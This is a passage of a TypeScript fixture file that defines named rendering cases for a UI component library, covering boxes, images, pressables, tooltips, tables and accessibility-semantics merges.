              transition: new TransitionSpec(StyleChannels.opacity | StyleChannels.transform),
              scrolled: new StyleDiff({ opacity: 0, transform: Transform2D.scale(0.6) }),
            }),
          ),
          new Box(
            new BoxStyle({
              width: 80,
              height: 32,
              background: photonTheme.surfaceSubtle,
              scrolled: new StyleDiff({ background: photonTheme.surface }),
              hover: new StyleDiff({ background: photonTheme.surfaceHighlight }),
            }),
          ),
        ),
      ),
    ),
    'pinned-collapsing': still(
      new Pinned(new Box(new BoxStyle({ height: 200 })), 56, { collapseExtent: 144 }),
    ),
    'header-collapsed-boxes': still(collapsedBoxes(false)),
    'header-collapsed-boxes-simulated': still(collapsedBoxes(true)),
    'box-hover-border-edge': still(
      new Box(
        new BoxStyle({
          width: 40,
          height: 40,
          border: Border.only(4, 1, photonTheme.border), // BorderSides.Bottom
          hover: new StyleDiff({ border: Border.only(4, 2, photonTheme.border) }),
        }),
      ),
    ),
    'box-hover-border-padded': still(
      new Box(
        new BoxStyle({
          width: 40,
          height: 40,
          padding: new EdgeInsets(8, 4, 8, 4),
          border: new Border(1, photonTheme.border),
          hover: new StyleDiff({ border: new Border(3, photonTheme.textPrimary) }),
          focus: new StyleDiff({ border: Border.only(8, 4, photonTheme.focusRing, 'dashed') }),
        }),
      ),
    ),
    'box-outline-border': still(
      column(
        0,
        new Box(
          new BoxStyle({
            width: 40,
            height: 40,
            border: withPatch(new Border(1, photonTheme.border), { overlay: true }),
            transition: new TransitionSpec(StyleChannels.colors),
            hover: new StyleDiff({ border: withPatch(new Border(3, photonTheme.textPrimary), { overlay: true }) }),
            pressed: new StyleDiff({ border: new Border(2, photonTheme.focusRing) }),
          }),
        ),
        new Box(
          new BoxStyle({
            width: 40,
            height: 40,
            padding: EdgeInsets.all(8),
            border: withPatch(new Border(4, photonTheme.border, 'dotted'), { align: 'center' }),
            hover: new StyleDiff({ border: new Border() }),
          }),
        ),
      ),
    ),
    'image-two-numbers': still(new Image('/a.png', 320, 200)),
    'image-width-alone': still(new Image(new ImageSource('/portrait.jpg', 1080, 1447), 540)),
    'image-height-alone': still(new Image(new ImageSource('/logo.svg', 132, 35), undefined, 28)),
    'image-neither': still(new Image(new ImageSource('/a.png', 240, 160))),
    'image-filling': still(image({ width: SizeValue.fill, aspectRatio: 4 / 5 })),
    'image-fill-height-alone': still(image({ height: SizeValue.fill })),
    'image-window-width': still(image({ width: SizeValue.windowMinus(200), aspectRatio: 4 / 5 })),
    'image-fill-and-number': still(image({ width: SizeValue.fill, height: 200 })),
    'image-fill-both-no-aspect': still(new Image('/a.png', SizeValue.fill, SizeValue.fill)),
    'image-zoomed-filling': still(
      new Image(photograph(), SizeValue.fill, undefined, 'cover', '', null, new CornerRadii(24), new Point(0.3, 0.7), 1.5, Math.fround(4 / 5)),
    ),
    'image-dark-pair-filling': still(
      new Image(photograph(), SizeValue.fill, undefined, 'cover', 'Chart', new ImageSource('/photo-dark.jpg', 1200, 900)),
    ),
    'image-filling-in-a-control': still(new Pressable(image({ width: SizeValue.fill }), () => {})),
    'pressable-through-wrappers': still(
      column(
        8,
        new Pressable(new InView(liftCard(), () => {}), () => {}),
        new Pressable(new AdaptiveNode(liftCard(), liftCard()), () => {}),
        new Pressable(
          new Image('/light.png', 40, 40, 'cover', 'logo', '/dark.png'),
          () => {},
        ),
      ),
    ),
    // A node that reports its child's size (#2067): a div that passes the child's fill and cap through, under a
    // control too, its marker the client's alone, and a stack reads through it to a layer that paints nothing.
    measured: still(
      column(
        8,
        new Measured(
          new Box(new BoxStyle({ width: SizeValue.fill, maxWidth: SizeValue.from(320), height: 40 })),
          () => {},
        ),
        new Pressable(new Measured(liftCard(), () => {}), () => {}),
        new Stack().with(liftCard()).with(new Measured(new Box(), () => {})),
      ),
    ),
    // A value that moves (#1559): the child built for the value the node appears at, in a wrapper that draws no
    // box; a control around it reads the fill and the cap of what it built, as it does through an InView.
    'animated-builder': still(
      new AnimatedBuilder(1, (value) => new Text(value === 0 ? 'at start' : 'after', 'bodyM', photonTheme.textPrimary), null, 0),
    ),
    'pressable-through-animated-builder': still(
      new Pressable(new AnimatedBuilder(1, () => liftCard(), null, 0), () => {}),
    ),
    'pressable-around-capped-animated-builder': still(
      new Pressable(
        new AnimatedBuilder(1, () => new Box(new BoxStyle({ width: SizeValue.fill, maxWidth: 640, height: 40 })), null, 0),
        () => {},
      ),
    ),
    // A Hero is its child (#1561): no element of its own, and a control around it reads the fill and the cap of what it holds.
    hero: still(new Hero('photo', new Text('shown', 'bodyM', photonTheme.textPrimary))),
    'pressable-around-capped-hero': still(
      new Pressable(new Hero('photo', new Box(new BoxStyle({ width: SizeValue.fill, maxWidth: 640, height: 40 }))), () => {}),
    ),
    'box-hover-drops-shadow': still(
      new Box(
        new BoxStyle({ width: 40, height: 40, elevation: 2, hover: new StyleDiff({ elevation: 0 }) }),
      ),
    ),
    badge: still(new Badge(7)),
    'badge-overflow': still(new Badge(140, 99, 'primary')),
    card: still(new Card(new Text('body', 'bodyM', photonTheme.textPrimary))),
    'checkbox-on': still(new Checkbox(true, null, VisualNode.fromString('Accept'))),
    'checkbox-off': still(new Checkbox(false)),
    chip: still(new Chip(VisualNode.fromString('Filter'))),
    'chip-selected': still(new Chip(VisualNode.fromString('Chosen'), 'filter', true)),
    divider: still(new Divider()),
    'divider-vertical': still(new Divider('none', 'vertical')),
    banner: still(new Banner('destructive', VisualNode.fromString('Careful'), VisualNode.fromString('Something needs attention'))),
    toast: still(new Toast(VisualNode.fromString('Card removed'), 'info', VisualNode.fromString('Undo'), () => {})),
    stepper: still(new Stepper(3)),
    // The label is the last knob of the constructor, the others at their defaults (#2144).
    'stepper-labelled': still(
      new Stepper(3, null, null, undefined, undefined, undefined, undefined, undefined, undefined, 'quantity'),
    ),
    pagination: still(new Pagination(5, 2)),
    'page-indicator': still(new PageIndicator(4, 1)),
    tooltip: still(new Tooltip(new Text('hover', 'bodyM', photonTheme.textPrimary), VisualNode.fromString('the tip'))),
    'tooltip-around-a-lent-pressable': still(
      new Tooltip(
        new Pressable(new IconButton(new Icon(IconGlyph.fromIcons('info')), 'Help'), () => {}),
        VisualNode.fromString('Opens the help'),
      ),
    ),
    'pressable-with-an-empty-label-around-a-button': still(
      new Pressable(new IconButton(new Icon(IconGlyph.fromIcons('info')), 'Help'), () => {}, ''),
    ),
    'pressable-around-a-trigger': still(
      new Pressable(new Anchored(new IconButton(new Icon(IconGlyph.fromIcons('info')), 'Help'), new Text('the panel')), () => {}, 'Open'),
    ),
    'pressable-around-a-link': still(
      new Pressable(new Link('/help', new Icon(IconGlyph.fromIcons('info'))), () => {}, 'Help'),
    ),
    'pressable-around-a-pressable-around-a-link': still(
      new Pressable(new Pressable(new Link('/help', new Icon(IconGlyph.fromIcons('info'))), () => {}), () => {}, 'Open'),
    ),
    'pressable-around-a-button-in-view': still(
      new Pressable(new InView(new Button(VisualNode.fromString('Save')), () => {}), () => {}),
    ),
    'pressable-around-a-pressable-around-a-button': still(
      new Pressable(new Pressable(new Button(VisualNode.fromString('Save')), () => {}), () => {}),
    ),
    'pressable-around-a-button-and-a-text': still(
      new Pressable(
        column(8, new Button(VisualNode.fromString('Save')), new Text('now', 'bodyM', photonTheme.textPrimary)),
        () => {},
      ),
    ),
    'pressable-around-a-full-width-button': still(
      new Pressable(
        new InView(new Button(VisualNode.fromString('Save'), 'primary', 'medium', null, null, null, false, true), () => {}),
        () => {},
      ),
    ),
    'pressable-around-a-button-that-fills-in-one-arm': still(
      new Pressable(
        new AdaptiveNode(
          new Button(VisualNode.fromString('Save'), 'primary', 'medium', null, null, null, false, true),
          new Button(VisualNode.fromString('Save')),
        ),
        () => {},
      ),
    ),
    'pressable-around-a-button-in-every-arm': still(
      new Pressable(
        new AdaptiveNode(new Button(VisualNode.fromString('Save')), new Button(VisualNode.fromString('Save now'))),
        () => {},
      ),
    ),
    'pressable-disabled-around-a-button': still(
      new Pressable(new Button(VisualNode.fromString('Save')), () => {}, null, null, true),
    ),
    'pressable-around-a-box-around-a-button': still(
      new Pressable(new Box(new BoxStyle({ padding: EdgeInsets.all(8) }), new Button(VisualNode.fromString('Save'))), () => {}),
    ),
    'pressable-around-a-yielded-checkbox': still(
      new Pressable(
        new Pressable(new Link('/help', new Icon(IconGlyph.fromIcons('info'))), () => {}, null, null, false, null, 'checkbox'),
        () => {}, 'Open'),
    ),
    'pressable-that-takes-no-keyboard-around-a-button': still(
      new Pressable(new IconButton(new Icon(IconGlyph.fromIcons('info')), 'Help'), () => {}, 'Open', null, false, null, 'button', false),
    ),
    'pressable-around-a-disabled-yielded-pressable': still(
      new Pressable(
        new Pressable(new Link('/help', new Icon(IconGlyph.fromIcons('info'))), () => {}, null, null, true),
        () => {}, 'Open'),
    ),
    'selected-pressable-around-a-control': still(
      column(
        8,
        new Pressable(new Pressable(new Text('Income'), () => {}), () => {}, null, true),
        new Pressable(new Pressable(new Text('Income'), () => {}, null, null, false, null, 'checkbox'), () => {}, null, true),
        new Pressable(new Pressable(new Text('Income'), () => {}, null, null, false, null, 'switch'), () => {}, null, true),
        new Pressable(new Pressable(new Link('/help', new Icon(IconGlyph.fromIcons('info'))), () => {}), () => {}, null, true),
      ),
    ),
    'expanded-choices': still(
      column(
        8,
        new Pressable(new Text('Daily'), () => {}, null, null, false, true, 'radio'),
        new Pressable(new Text('Lisbon'), () => {}, null, null, false, true, 'option'),
        new Pressable(new Pressable(new Text('Lisbon'), () => {}, null, null, false, null, 'option'), () => {}, null, null, false, true),
        new Pressable(new Pressable(new Text('Income'), () => {}, null, null, false, null, 'checkbox'), () => {}, null, null, false, true),
      ),
    ),
    'pressable-around-a-host-around-a-control': still(
      column(
        8,
        new Pressable(new Group(new Pressable(new Text('Go'), () => {}), 'Trip'), () => {}, 'Open', true),
        new Pressable(new Group(new Pressable(new Text('Go'), () => {})), () => {}, 'Open'),
        new Pressable(new LiveRegion(new Pressable(new Text('Go'), () => {})), () => {}, 'Open'),
        new Pressable(new Semantics(new Pressable(new Text('Go'), () => {}), 'Trip'), () => {}, 'Open'),
        new Pressable(new Adjustable(new Pressable(new Text('Go'), () => {}, null, null, false, null, 'radio'), () => {}, null, 'radiogroup'), () => {}, 'Open'),
      ),
    ),
    'pressable-around-a-field': still(
      column(
        8,
        new Pressable(new TextEntry('Lisbon', () => {}), () => {}),
        new Pressable(
          new TextEntry('Lisbon', () => {}, null, null, false, false, null, false, null, 'text', null, 'bodyL', false, 3),
          () => {},
        ),
        new Pressable(new TextInput('Lisbon', () => {}), () => {}),
      ),
    ),
    'texts-with-no-words': still(
      column(
        8,
        new Text(''),
        new Text('', null, null, 0, null, false, false, null, 0, false, false, [new TextRun('Lisbon'), new TextRun('')]),
        new Tooltip(new Text('hover'), new Text('')),
        new MergeSemantics(new Text(''), 1),
      ),
    ),
    'text-with-no-runs': still(new Text('Lisbon', null, null, 0, null, false, false, null, 0, false, false, [])),
    'names-with-no-words': still(
      column(
        8,
        new Pressable(new Text('Income'), () => {}, ''),
        new Pressable(new Pressable(new Link('/help', new Icon(IconGlyph.fromIcons('info'))), () => {}, ''), () => {}, 'Open'),
        new Link('/help', new Text('Help'), ''),
        new Icon(IconGlyph.fromIcons('info'), null, null, ''),
        new Drawing(
          new VectorDrawing(0, 0, 10, 10, [new VectorShape('M0 0 L10 0 L0 10 Z', VectorPaint.solid({ r: 17, g: 24, b: 39, a: 255 }))]),
          10, 0, null, '',
        ),
        new Drawing(
          new VectorDrawing(0, 0, 10, 10, [
            withPatch(new VectorShape('M0 0 L10 0 L0 10 Z', VectorPaint.solid({ r: 17, g: 24, b: 39, a: 255 })),
              { label: '', onPressed: () => {} }),
          ]),
          10, 0, null, '',
        ),
        new Overlay(new Text('Saved'), true, ''),
        new CameraPreview({ id: 'feed' }, 320, 240),
      ),
    ),
    'tooltip-escaped-message': still(
      new Tooltip(new Text('save', 'bodyM', photonTheme.textPrimary), VisualNode.fromString('Save & close <now>')),
    ),
    'tooltips-component-messages': still(
      column(
        8,
        new Tooltip(new Text('one', 'bodyM', photonTheme.textPrimary), new Button(VisualNode.fromString('Save'))),
        new Tooltip(new Text('two', 'bodyM', photonTheme.textPrimary), new Button(VisualNode.fromString('Discard'))),
      ),
    ),
    'tooltip-empty-message': still(
      column(
        8,
        new Tooltip(new Text('one', 'bodyM', photonTheme.textPrimary), new Box(new BoxStyle({ width: 8 }))),
        new Tooltip(new Text('two', 'bodyM', photonTheme.textPrimary), new Box(new BoxStyle({ width: 8 }))),
      ),
    ),
    tabs: still(new Tabs(['One', 'Two', 'Three'], 1)),
    'search-field': still(new SearchField('term')),
    'text-input': still(new TextInput('value', null, new Text('Label'))),
    'text-input-kind': still(
      new TextInput('a@b', null, new Text('E-mail'), null, new Text('Where the receipt goes'), null, null, 'large', null, 'email', 'to', '@work'),
    ),
    // Several lines (#2836): the first stands where the field of one line has its text, with what is beside it on that line.
    'text-input-lines': still(
      new TextInput(
        'one\ntwo', () => {}, new Text('Message'), null, new Text('Typed into'), null, new Icon(IconGlyph.fromIcons('mail')), 'large',
        new Icon(IconGlyph.fromIcons('info')), 'text', 'to', 'all', null, null, false, false, false, null, null, 4,
      ),
    ),
    'text-input-typed': still(new TextInput('value', () => {}, new Text('Label'), null, new Text('Typed into'))),
    'money-input': still(new MoneyInput(123450n, null, new Text('Price'), Currency.euro, null, null, null, new Text('VAT included'))),
    'number-input': still(new NumberInput(3, null, new Text('Lead time'), 'days', 1, 30, null, new Text('Working days'))),
    'radio-group': still(new RadioGroup(['a', 'b'], 0)),
    'radio-group-named-by-its-title': still(new RadioGroup(['a', 'b'], 0, () => {}, VisualNode.fromString('Plan'))),
    'titled-checkboxes-beside-a-heading': still(
      new Group(
        column(
          8,
          new LabelPart(new Text('Notifications', 'label', photonTheme.textPrimary)),
          new Checkbox(false, () => {}, VisualNode.fromString('Email')),
          new Checkbox(true, () => {}, VisualNode.fromString('SMS')),
        ),
      ),
    ),
    'disabled-radio-group-beside-a-heading': still(
      new Group(
        column(
          8,
          new LabelPart(new Text('Delivery', 'label', photonTheme.textPrimary)),
          Object.assign(new RadioGroup(['a', 'b'], 0, () => {}, VisualNode.fromString('Shipping')), { disabled: true }),
        ),
      ),
    ),
    'empty-state': still(new EmptyState(new Icon(IconGlyph.fromIcons('search')), VisualNode.fromString('Nothing here'), VisualNode.fromString('Try another term'))),
    'icon-even-odd': still(new Icon(new IconGlyph('ring', 'M12 2a10 10 0 1 0 0 20a10 10 0 1 0 0-20zM12 7a5 5 0 1 0 0 10a5 5 0 1 0 0-10z', 'fill', '0 0 24 24', 2, true))),
    'menu-closed': still(new Menu(new Button(VisualNode.fromString('Open')), [new MenuItem('One'), new MenuItem('Two')])),
    'context-menu-closed': still(
      new ContextMenu(new Text('row', 'bodyM', photonTheme.textPrimary), [
        new MenuItem('Rename'),
        Object.assign(new MenuItem('Delete'), { destructive: true }),
      ]),
    ),
    dialog: still(
      new Dialog(VisualNode.fromString('Delete this?'), VisualNode.fromString('It cannot be undone.'), [
        new DialogAction(VisualNode.fromString('Cancel'), null, 'ghost'),
        new DialogAction(VisualNode.fromString('Delete')),
      ]),
    ),
    'list-item': still(new ListItem(VisualNode.fromString('Title'), VisualNode.fromString('and a subtitle'))),
    'list-view': still(
      new ListView(
        3,
        48,
        (index: number) => new Text(`row ${index}`, 'bodyM', photonTheme.textPrimary),
      ),
    ),
    table: still(
      new Table(
        ['Name', 'Size'],
        [
          ['a', '1'],
          ['b', '2'],
        ],
      ),
    ),
    'data-table': still(
      new DataTable(
        [
          new DataColumn('Name', GridTrack.flex()),
          new DataColumn('Size', GridTrack.fixed(80), 'end'),
        ],
        [
          new DataRow('a', [
            new Text('alpha', 'bodyM', photonTheme.textPrimary),
            new Text('1', 'bodyM', photonTheme.textPrimary),
          ]),
        ],
      ),
    ),
    'list-with-a-style': still(
      new List(
        [
          new ListItem(VisualNode.fromString('Inbox')),
          new ListItem(VisualNode.fromString('Sent'), null, null, new ListTheme({ itemHeight: 71 })),
        ],
        true,
        new ListTheme({ itemHeight: 61 }),
      ),
    ),
    'table-with-builders': still(
      new Table(
        ['Name', 'Size'],
        [['a', '1']],
        (i: number) => new Text(i === 0 ? 'Who' : 'How much', 'bodyM', photonTheme.textPrimary),
        (_row: number, column: number) =>
          column === 1 ? new Icon(IconGlyph.fromIcons('check')) : new Text('alpha', 'bodyM', photonTheme.textPrimary),
        new TableTheme({ rowMinHeight: 53 }),
      ),
    ),
    'data-table-header-builder': still(
      new DataTable(
        [
          new DataColumn('Name', GridTrack.flex(), 'start', true),
          new DataColumn('Size', GridTrack.fixed(80), 'end', true),
        ],
        [
          new DataRow('a', [
            new Text('alpha', 'bodyM', photonTheme.textPrimary),
            new Text('1', 'bodyM', photonTheme.textPrimary),
          ]),
        ],
        (i: number) => new Text(i === 0 ? 'Who' : 'How much'),
        new TableTheme({ dataRowHeight: 59 }),
        { sortColumn: 1, sortDirection: 'ascending', onSort: () => undefined },
      ),
    ),
    'data-table-columns': still(
      new DataTable(
        [
          new DataColumn('Name', GridTrack.flex()),
          new DataColumn('Size', GridTrack.fixed(80), 'end'),
        ],
        [
          new DataRow('a', [
            new Text('alpha', 'bodyM', photonTheme.textPrimary),
            new Text('1', 'bodyM', photonTheme.textPrimary),
          ]),
        ],
        null,
        null,
        { columnOrder: [1, 0], onColumnsReordered: () => undefined, onColumnResized: () => undefined },
      ),
    ),
    'table-view': still(
      new TableView(
        new UniformTableSpans(6, 28),
        new UniformTableSpans(4, 96),
        (row: number, column: number) => new Text(`${row}:${column}`, 'caption', photonTheme.textPrimary),
        1,
        1,
        3,
        undefined,
        undefined,
        [
          new TableViewCell(0, 0, new Box(new BoxStyle({ border: new Border(2, photonTheme.focusRing) })), true, 2, 2),
        ],
        null,
        null,
        null,
        'grid',
      ),
    ),
    'table-view-table': still(tableAs('table')),
    'table-view-grid': still(tableAs('grid')),
    'table-view-unfocusable': still(
      new TableView(
        new UniformTableSpans(3, 28),
        new UniformTableSpans(2, 96),
        (row: number, column: number) => new Text(`${row}:${column}`, 'caption', photonTheme.textPrimary),
        1,
        0,
        3,
        undefined,
        undefined,
        null,
        null,
        null,
        null,
        null,
        false,
      ),
    ),
    spreadsheet: still(spreadsheet()),
    'spreadsheet-editing': still(new Spreadsheet(editing(), SizeValue.fill, SizeValue.fixed(240))),
    // Two spreadsheets on one page, two tables with no label, two group table views with none and two grids of
    // one label (the same month twice), each owning its own cells (#1115, #1426).
    'two-spreadsheets': still(column(8, spreadsheet(), spreadsheet())),
    'two-unlabelled-tables': still(column(8, unlabelled(), unlabelled())),
    'two-unlabelled-group-tables': still(column(8, unlabelledGroup(), unlabelledGroup())),
    'two-calendars': still(column(8, new Calendar(dateOnly(2026, 7, 17)), new Calendar(dateOnly(2026, 7, 17)))),
    'formula-bar': still(new FormulaBar(editing())),
    'name-box': still(new NameBox(editing())),
    'name-box-invalid': still(new NameBox(namedNothing())),
    'status-bar': still(new StatusBar(summing())),
    'status-bar-general': still(new StatusBar(summing('123456789012', '1', '2'))),
    'status-bar-small': still(new StatusBar(summing('0.0000000001', '-0.0000000003', 'text'))),
    'popover-closed': still(
      new Popover(
        new Button(VisualNode.fromString('Info')),
        new Text('the content', 'bodyM', photonTheme.textPrimary),
        false,
      ),
    ),
    'drawer-open': still(new Drawer(new Text('side', 'bodyM', photonTheme.textPrimary), true)),
    accordion: still(
      new Accordion([
        Object.assign(new AccordionItem(VisualNode.fromString('First')), { content: new Text('one', 'bodyM', photonTheme.textPrimary) }),
        Object.assign(new AccordionItem(VisualNode.fromString('Second')), { content: new Text('two', 'bodyM', photonTheme.textPrimary) }),
      ]),
    ),
    'select-opens': { node: new Select(['alpha', 'beta', 'gamma'], 0), presses: [0] },
    'select-grouped-opens': {
      node: new Select(['Lisboa'], 0, null, null, [new OptionGroup('A seguir', ['Braga', 'Faro'])]),
      presses: [0],
    },
    'merge-a-checkbox-and-its-description': still(
      new MergeSemantics(
        line(false, new Checkbox(true, null, VisualNode.fromString('Agree')), new Text('to the terms', 'bodyM', photonTheme.textPrimary)),
      ),
    ),
    // A merge that is a HEADING (#1611), and the navigation's content half: the C# fixture's cases, written alike.
    'merge-a-heading-over-a-text': still(new MergeSemantics(new Text('Inbox', 'title', photonTheme.textPrimary), 1)),
    'merge-a-heading-over-a-row': still(
      new MergeSemantics(
        line(false, new Text('Acme', 'title', photonTheme.textPrimary), new Text('beta', 'caption', photonTheme.textPrimary)),
        1,
      ),
    ),
    'merge-a-heading-over-an-image': still(new MergeSemantics(new Image('/logo.png', 96, 24, 'cover', 'Acme'), 1)),
    'merge-a-heading-keeps-a-control': still(
      new MergeSemantics(
        line(
          false,
          new Text('Inbox', 'title', photonTheme.textPrimary),
          new Pressable(new Text('Close', 'bodyM', photonTheme.textPrimary), () => {}),
        ),
        2,
      ),
    ),
    // And one that says nothing is no heading (#2060): a title of spaces, and one made only of controls.
    'merge-a-heading-with-nothing-to-say': still(new MergeSemantics(new Text('  ', 'title', photonTheme.textPrimary), 1)),
    'merge-a-heading-of-controls-alone': still(
      new MergeSemantics(
        line(false, new Pressable(new Text('Choose an account', 'bodyM', photonTheme.textPrimary), () => {})),
        1,
      ),
    ),
    'merge-a-heading-that-is-a-link': still(
      new MergeSemantics(
        new Text('', 'title', photonTheme.textPrimary, 0, null, false, false, null, 0, false, false, [
          withPatch(new TextRun('Acme', null, false), { destination: '/home' }),
        ]),
        1,
      ),
    ),
    // Named by its author, over a control or not, and what an inner merge already made one control of.
    'merge-a-heading-of-a-group-over-a-picture': still(
      new MergeSemantics(new Group(new Image('/logo.png', 96, 24), 'Acme'), 1),
    ),
    'merge-a-heading-around-a-merged-group': still(
      new MergeSemantics(
        new MergeSemantics(
          new Group(new Pressable(new Text('Choose', 'bodyM', photonTheme.textPrimary), () => {}), 'Acme'),
        ),
        1,
      ),
    ),
    'merge-a-heading-around-a-merged-named-link': still(
      new MergeSemantics(
        new MergeSemantics(new Semantics(new Link('/', new Image('/logo.png', 96, 24)), 'Acme')),
        1,
      ),
    ),
    'merge-a-heading-over-a-picture-named-with-spaces': still(
      new MergeSemantics(new Image('/logo.png', 96, 24, 'cover', '  '), 1),
    ),
    'merge-a-heading-named-over-a-link': still(
      new MergeSemantics(new Semantics(new Link('/', new Image('/logo.png', 96, 24)), 'Acme'), 1),
    ),
    'merge-a-heading-of-a-named-group': still(
      new MergeSemantics(
        new Group(
          line(
            false,
            new Text('beta', 'caption', photonTheme.textPrimary),
            new Pressable(new Text('Choose', 'bodyM', photonTheme.textPrimary), () => {}),
          ),
          'Acme',
        ),
        1,
      ),
    ),
    'merge-a-heading-around-a-merged-link': still(
      new MergeSemantics(
        new MergeSemantics(
          new Text('', 'title', photonTheme.textPrimary, 0, null, false, false, null, 0, false, false, [
            new TextRun('Welcome to '),
            withPatch(new TextRun('Acme', null, false), { destination: '/home' }),
          ]),
        ),
        1,
      ),
    ),
    'app-bar-row-title': still(
      new AppBar(line(false, new Text('Acme'), new Text('beta', 'caption')), null, [
        new IconButton(new Icon(IconGlyph.fromIcons('search')), 'Search'),
        new Text('Help'),
      ]),
    ),
    'list-detail-titles': still(
      new ListDetail(
        () => new Text('The list'),
        () => new Text('The message'),
        null,
        () => VisualNode.fromString('Inbox'),
        () => VisualNode.fromString('Message'),
      ),
    ),
    'bottom-navigation-node-icons': still(
      new BottomNavigation(
        [
          Object.assign(
            new NavItem(new Icon(IconGlyph.fromIcons('person')), 'Home', new Icon(IconGlyph.fromIcons('heart'))),
            { badgeCount: 2 },
          ),
          new NavItem(new Icon(new IconGlyph('pack', 'M1 1h3v3H1z')), 'Pack'),
          new NavItem(new Icon(IconGlyph.fromIcons('mail'), null, photonTheme.textPrimary), 'Mail'),
        ],
        0,
      ),
    ),
    'merge-read-content': still(
      new MergeSemantics(
        line(
          false,
          new Text('Total', 'bodyM', photonTheme.textPrimary),
          new ExcludeSemantics(new Text('JD', 'bodyM', photonTheme.textPrimary)),
          new Text('42 EUR', 'bodyM', photonTheme.textPrimary),
        ),
      ),
    ),
    'navigable-keyed-rows': still(
      new Navigable(
        () => undefined,
        [gridRow(null, 'Name'), gridRow('a', 'Ada'), gridRow('b', 'Bo'), new Building(gridRow('c', 'Cy'))] as never,
        'People',
        'grid',
        true,
      ),
    ),
    'stack-keyed-layers': still(
      stacked(
        keyed('a', word('Under')),
        word('Between'),
        keyed('b', new Positioned(word('Over') as never, 0)),
        new Building(keyed('c', word('Built'))),
      ),
    ),
    'custom-layout-keyed-children': still(
      placed(new LayoutId('first', word('First') as never, { key: 'a' } as never), new LayoutId('second', word('Second') as never)),
    ),
    'exclude-a-subtree': still(
      line(
        false,
        new ExcludeSemantics(new Text('Decoration', 'bodyM', photonTheme.textPrimary)),
        new Text('Shown', 'bodyM', photonTheme.textPrimary),
      ),
    ),
    'exclude-not-excluding': still(
      new ExcludeSemantics(new Text('Read', 'bodyM', photonTheme.textPrimary), false),
    ),
    'layer-titled-by-its-part': still(
      new Overlay(
        column(
          8,
          new LabelPart(new Text('Rename file', 'title', photonTheme.textPrimary)),
          new Text('The name is shared.', 'bodyM', photonTheme.textPrimary),
        ), true, 'Settings'),
    ),
    'part-outside-every-layer': still(new LabelPart(new Text('Orders', 'bodyM', photonTheme.textPrimary))),
    'layer-titled-by-a-part-inside-a-part': still(
      new Overlay(
        new LabelPart(
          line(
            false,
            new LabelPart(new Text('Rename', 'title', photonTheme.textPrimary)),
            new Text('file', 'title', photonTheme.textPrimary),
          ),
        ),
      ),
    ),
    'field-named-and-described-by-its-parts': still(
      column(
        8,
        new LabelPart(new Text('Email', 'label', photonTheme.textPrimary)),
        new TextEntry('', () => {}, null, null, false, false, 'Required'),
        new DescriptionPart(new Text('We never share it.', 'caption', photonTheme.textPrimary)),
      ),
    ),
    'group-named-by-its-part': still(
      new Group(
        column(
          8,
          new LabelPart(new Text('Shipping', 'title', photonTheme.textPrimary)),
          new Text('Two days', 'bodyM', photonTheme.textPrimary),
        ),
      ),
    ),
    'checkbox-named-by-the-part-beside-it': still(
      line(
        false,
        new Pressable(new Box(new BoxStyle({ width: 22, height: 22 })), () => {}, null, true, false, null, 'checkbox'),
        new LabelPart(new Text('I accept', 'bodyM', photonTheme.textPrimary)),
      ),
    ),
    'part-named-by-its-author': still(
      line(
        false,
        new Semantics(
          line(false, new Icon(IconGlyph.fromIcons('mail')), new Box(new BoxStyle({ width: 8, height: 8 }))),
          'Inbox',
        ),
        new Text('Shown', 'bodyM', photonTheme.textPrimary),
      ),
    ),
    'part-with-no-name': still(new Semantics(new Text('Draft', 'bodyM', photonTheme.textPrimary))),
    'merge-a-named-part': still(
      new MergeSemantics(
        line(
          false,
          new Semantics(
            line(false, new Icon(IconGlyph.fromIcons('warning')), new Box(new BoxStyle({ width: 8, height: 8 }))),
            'Warning',
          ),
          new Text('Disk almost full', 'bodyM', photonTheme.textPrimary),
        ),
      ),
    ),
    'merge-a-set-of-radios-a-part-names': still(new MergeSemantics(namedByItsPart(radios))),
    'merge-a-heading-around-a-set-of-radios-a-part-names': still(new MergeSemantics(namedByItsPart(radios), 2)),
    'merge-a-group-a-part-names': still(new MergeSemantics(namedByItsPart((content) => new Group(content)))),
    'merge-a-heading-around-a-group-a-part-names': still(new MergeSemantics(namedByItsPart((content) => new Group(content)), 2)),
    'merge-a-live-region-a-part-names': still(new MergeSemantics(namedByItsPart((content) => new LiveRegion(content)))),
    'merge-a-heading-around-a-live-region-a-part-names': still(
      new MergeSemantics(namedByItsPart((content) => new LiveRegion(content)), 2),
    ),
    'merge-a-group-its-author-named': still(
      new MergeSemantics(
        line(
          false,
          new Group(new Text('Monthly', 'bodyM', photonTheme.textPrimary), 'Plan'),
          new Text('Billing', 'bodyM', photonTheme.textPrimary),
        ),
      ),
    ),
    'merge-a-group-named-twice': still(
      new MergeSemantics(namedByItsPart((content) => new Group(content, 'Settings'))),
    ),
    'merge-a-group-that-holds-a-control': still(
      new MergeSemantics(
        namedByItsPart(
          (content) =>
            new Group(line(false, content, new Pressable(new Text('Change', 'bodyM', photonTheme.textPrimary), () => {}))),
        ),
      ),
    ),
    'merge-a-setting': still(new MergeSemantics(setting())),
    'merge-a-merged-setting': still(new MergeSemantics(line(false, new MergeSemantics(setting()), body('home')))),
    'merge-a-consent-that-links': still(
      new MergeSemantics(
        line(
          false,
          ticked(),
          new LabelPart(
            new Text('', 'bodyM', photonTheme.textPrimary, 0, null, false, false, null, 0, false, false, [
              new TextRun('I accept the '),
              withPatch(new TextRun('terms', null, false), { destination: '/terms' }),
            ]),
          ),
          body('today'),
        ),
      ),
    ),
    'merge-a-table': still(
      new MergeSemantics(
        cells(
          new Group(line(false, new LabelPart(body('Plan')), body('Monthly'))),
          line(false, new LabelPart(body('Mail')), new TextEntry('', () => {})),
        ),
      ),
    ),
    'merge-a-dialog-inside': still(
      new MergeSemantics(line(false, body('Backup'), new Group(new Overlay(body('Copying'), true, 'Copy')))),
    ),
    'merge-a-heading-that-holds-a-control': still(
      new MergeSemantics(
        line(false, new MergeSemantics(line(false, body('Backup'), new Pressable(body('Now'), () => {})), 2), body('today')),
      ),
    ),
    'merge-a-button-whose-words-are-a-merge': still(
      new MergeSemantics(line(false, new Pressable(new MergeSemantics(body('Terms')), () => {}), body('today'))),
    ),
    'merge-a-merged-group-after-a-control': still(
      new MergeSemantics(
        line(
          false,
          new Pressable(body('Go'), () => {}),
          new MergeSemantics(new Group(line(false, body('Monthly'), ticked()), 'Plan')),
        ),
      ),
    ),
    'merge-a-checkbox-named-around-a-named-group': still(
      new MergeSemantics(
        line(
          false,
          ticked(),
          new LabelPart(
            line(
              false,
              new MergeSemantics(body('Backup')),
              new Group(line(false, body('Monthly'), new Pressable(body('Change'), () => {})), 'Plan'),
            ),
